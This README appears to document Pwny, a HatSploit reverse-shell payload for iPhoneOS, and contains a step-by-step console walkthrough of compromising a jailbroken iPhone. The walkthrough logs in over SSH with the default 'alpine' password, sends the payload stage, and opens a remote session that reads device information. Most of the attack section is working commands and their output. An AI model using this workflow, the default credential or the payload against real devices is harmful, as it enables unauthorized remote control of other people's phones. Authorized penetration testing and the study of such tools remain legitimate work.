Pwny is an implementation of a native-code HatSploit payload for iPhoneOS, designed for portability, embeddability, and low resource utilization.

## Practising

First of all, our target should be jailbroken with SSH enabled and unpatched `Cydia.app` vulnerability. `Cydia.app` vulnerability is a default password for user mobile that can be used to log in over SSH - `alpine`.

Our goal is to log in over SSH (using `exploit/iphoneos/ssh/cydia_default_password`) and load our Pwny payload to device (`iphoneos/aarch64/pwny_reverse_tcp`).

```
(hsf)> use exploit/iphoneos/ssh/cydia_default_password
[*] Using default payload unix/generic/bash_reverse_tcp...
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)> set rhost 192.168.1.65
[i] RHOST ==> 192.168.1.65
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)> set payload iphoneos/aarch64/pwny_reverse_tcp
[i] PAYLOAD ==> iphoneos/aarch64/pwny_reverse_tcp
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)> run
[*] Exploiting 192.168.1.65...
[*] Ensuring payload size...
[*] Sending payload stage...
[*] Listening on port 8888...
[*] Executing payload...                 
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)>
```

And we got a session with our target device.

```
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type    Host            Port    
    --    --------    ----    ----            ----    
    0     iphoneos    pwny    192.168.1.65    8888    
 
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)>
```

Let's interact with it.

```
(hsf: exploit: iPhoneOS SSH Cydia.app Default Password)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
 
[*] Loading Pwny commands...
[i] Loaded 4 commands.
 
pwny > sysinfo
[i] Model: iPhone
[i] Battery: 50
[i] Version: 13.2.2
[i] Name: enty8080
pwny >
```